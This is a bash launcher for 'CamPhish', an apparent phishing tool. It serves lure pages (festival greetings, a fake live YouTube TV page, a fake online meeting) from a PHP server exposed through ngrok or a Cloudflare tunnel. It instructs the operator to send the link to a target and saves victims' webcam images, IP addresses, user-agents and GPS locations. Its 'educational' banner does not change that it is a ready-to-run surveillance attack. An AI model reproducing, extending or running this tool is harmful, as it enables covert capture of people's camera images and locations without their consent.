#!/usr/bin/env bash

clear
echo "======================================"
echo "  CamPhish - Permission Capture Flow  "
echo "======================================"
echo "Educational / Authorized Testing Only"
echo ""

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

# Version info
VERSION="2.1"

# Check dependencies
echo -e "${YELLOW}[*] Checking dependencies...${NC}"
DEPS_MISSING=0

# Check PHP
if ! command -v php &> /dev/null; then
    echo -e "${RED}[!] PHP is not installed${NC}"
    DEPS_MISSING=1
else
    PHP_VERSION=$(php -v | head -n1 | awk '{print $2}')
    echo -e "${GREEN}[+] PHP installed: $PHP_VERSION${NC}"
fi

# Check wget
if ! command -v wget &> /dev/null; then
    echo -e "${YELLOW}[!] wget not found, will use curl if available${NC}"
fi

# Check curl
if ! command -v curl &> /dev/null; then
    echo -e "${RED}[!] curl is required${NC}"
    DEPS_MISSING=1
else
    echo -e "${GREEN}[+] curl installed${NC}"
fi

# Check unzip for cloudflared if needed
if ! command -v unzip &> /dev/null; then
    echo -e "${YELLOW}[!] unzip not found (may be needed for cloudflared)${NC}"
fi

if [ $DEPS_MISSING -eq 1 ]; then
    echo -e "${RED}[!] Missing dependencies. Please install required packages and try again.${NC}"
    exit 1
fi

# Architecture detection
ARCH=$(uname -m)
OS=$(uname -s)

echo -e "${GREEN}[+] System: $OS ($ARCH)${NC}"

# Select tunnel provider
echo ""
echo "Select tunnel provider:"
echo "  1) ngrok"
echo "  2) Cloudflare Tunnel (cloudflared)"
read -p "Choice [1-2]: " TUNNEL_CHOICE

case $TUNNEL_CHOICE in
    1)
        TUNNEL_PROVIDER="ngrok"
        if ! command -v ngrok &> /dev/null; then
            echo -e "${YELLOW}[!] ngrok not found. Attempting to download...${NC}"
            if [ "$OS" = "Linux" ]; then
                wget -q https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-linux-amd64.zip -O ngrok.zip
                unzip -q ngrok.zip
                chmod +x ngrok
                sudo mv ngrok /usr/local/bin/
                rm ngrok.zip
            elif [ "$OS" = "Darwin" ]; then
                wget -q https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-darwin-amd64.zip -O ngrok.zip
                unzip -q ngrok.zip
                chmod +x ngrok
                sudo mv ngrok /usr/local/bin/
                rm ngrok.zip
            else
                echo -e "${RED}[!] Please install ngrok manually${NC}"
                exit 1
            fi
        fi
        # Authenticate if token provided
        if [ -n "$NGROK_AUTHTOKEN" ]; then
            ngrok config add-authtoken "$NGROK_AUTHTOKEN"
            echo -e "${GREEN}[+] ngrok authenticated${NC}"
        else
            echo -e "${YELLOW}[!] No NGROK_AUTHTOKEN set. You may need to authenticate manually.${NC}"
        fi
        ;;
    2)
        TUNNEL_PROVIDER="cloudflare"
        if ! command -v cloudflared &> /dev/null; then
            echo -e "${YELLOW}[!] cloudflared not found. Attempting to download...${NC}"
            # Download latest version 2026.5.2 or newer per search results
            if [ "$OS" = "Linux" ]; then
                wget -q https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64 -O cloudflared
                chmod +x cloudflared
                sudo mv cloudflared /usr/local/bin/
            elif [ "$OS" = "Darwin" ]; then
                wget -q https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-darwin-amd64 -O cloudflared
                chmod +x cloudflared
                sudo mv cloudflared /usr/local/bin/
            else
                echo -e "${RED}[!] Please install cloudflared manually${NC}"
                exit 1
            fi
        fi
        ;;
    *)
        echo -e "${RED}[!] Invalid choice${NC}"
        exit 1
        ;;
esac

# Select lure template
echo ""
echo "Select lure page:"
echo "  1) Festival Wishing"
echo "  2) Live YouTube TV"
echo "  3) Online Meeting"
read -p "Choice [1-3]: " TEMPLATE_CHOICE

case $TEMPLATE_CHOICE in
    1)
        TEMPLATE_FILE="festivalwishes.html"
        echo ""
        read -p "Enter festival name (e.g., Diwali, Eid): " FES_NAME
        echo "Select style:"
        echo "  1) Indian"
        echo "  2) Islamic"
        read -p "Choice [1-2]: " STYLE_CHOICE
        if [ "$STYLE_CHOICE" = "2" ]; then
            TEMPLATE_FILE="festivalwishes_islamic.html"
        fi
        ;;
    2)
        TEMPLATE_FILE="LiveYTTV.html"
        ;;
    3)
        TEMPLATE_FILE="OnlineMeeting.html"
        ;;
    *)
        echo -e "${RED}[!] Invalid choice, using festivalwishes.html${NC}"
        TEMPLATE_FILE="festivalwishes.html"
        ;;
esac

echo -e "${GREEN}[+] Using template: $TEMPLATE_FILE${NC}"

# Create working directory
WORK_DIR="camphish_$(date +%s)"
mkdir -p "$WORK_DIR"
cp -r ./* "$WORK_DIR/" 2>/dev/null
cd "$WORK_DIR" || exit 1

# Create necessary directories
mkdir -p captures images

# Start PHP server in background
echo -e "${YELLOW}[*] Starting PHP server on 127.0.0.1:3333...${NC}"
php -S 127.0.0.1:3333 > /dev/null 2>&1 &
PHP_PID=$!
echo -e "${GREEN}[+] PHP server started (PID: $PHP_PID)${NC}"

# Start tunnel
echo -e "${YELLOW}[*] Starting tunnel...${NC}"
if [ "$TUNNEL_PROVIDER" = "ngrok" ]; then
    ngrok http 3333 --log=stdout > ngrok.log 2>&1 &
    NGROK_PID=$!
    sleep 5
    # Get public URL from ngrok API
    PUBLIC_URL=$(curl -s http://127.0.0.1:4040/api/tunnels | grep -o '"public_url":"[^"]*"' | head -1 | cut -d'"' -f4)
else
    cloudflared tunnel --url http://127.0.0.1:3333 --logfile cloudflared.log > /dev/null 2>&1 &
    CLOUDFLARE_PID=$!
    sleep 5
    PUBLIC_URL=$(grep -o 'https://[a-zA-Z0-9.-]*\.trycloudflare\.com' cloudflared.log | head -1)
fi

if [ -z "$PUBLIC_URL" ]; then
    echo -e "${RED}[!] Failed to get public URL${NC}"
    kill $PHP_PID 2>/dev/null
    exit 1
fi

echo -e "${GREEN}[+] Public URL: $PUBLIC_URL${NC}"

# Process index.php with dynamic URL
sed -i "s|{{PUBLIC_URL}}|$PUBLIC_URL|g" index.php 2>/dev/null
if [ -n "$FES_NAME" ]; then
    sed -i "s|{{FES_NAME}}|$FES_NAME|g" index.php 2>/dev/null
fi

echo ""
echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}[+] CamPhish is running!${NC}"
echo -e "${GREEN}[+] Send this link to target: $PUBLIC_URL${NC}"
echo -e "${GREEN}[+] Captured data will be saved in:${NC}"
echo -e "${GREEN}    - captures/       (webcam images)${NC}"
echo -e "${GREEN}    - saved.ip.txt    (IP and User-Agent)${NC}"
echo -e "${GREEN}    - saved.locations.txt (GPS data)${NC}"
echo -e "${GREEN}========================================${NC}"
echo ""
echo "Press Ctrl+C to stop and run cleanup"

# Wait for interrupt
trap 'echo -e "${YELLOW}[*] Stopping...${NC}"; kill $PHP_PID 2>/dev/null; kill $NGROK_PID 2>/dev/null; kill $CLOUDFLARE_PID 2>/dev/null; exit 0' INT
wait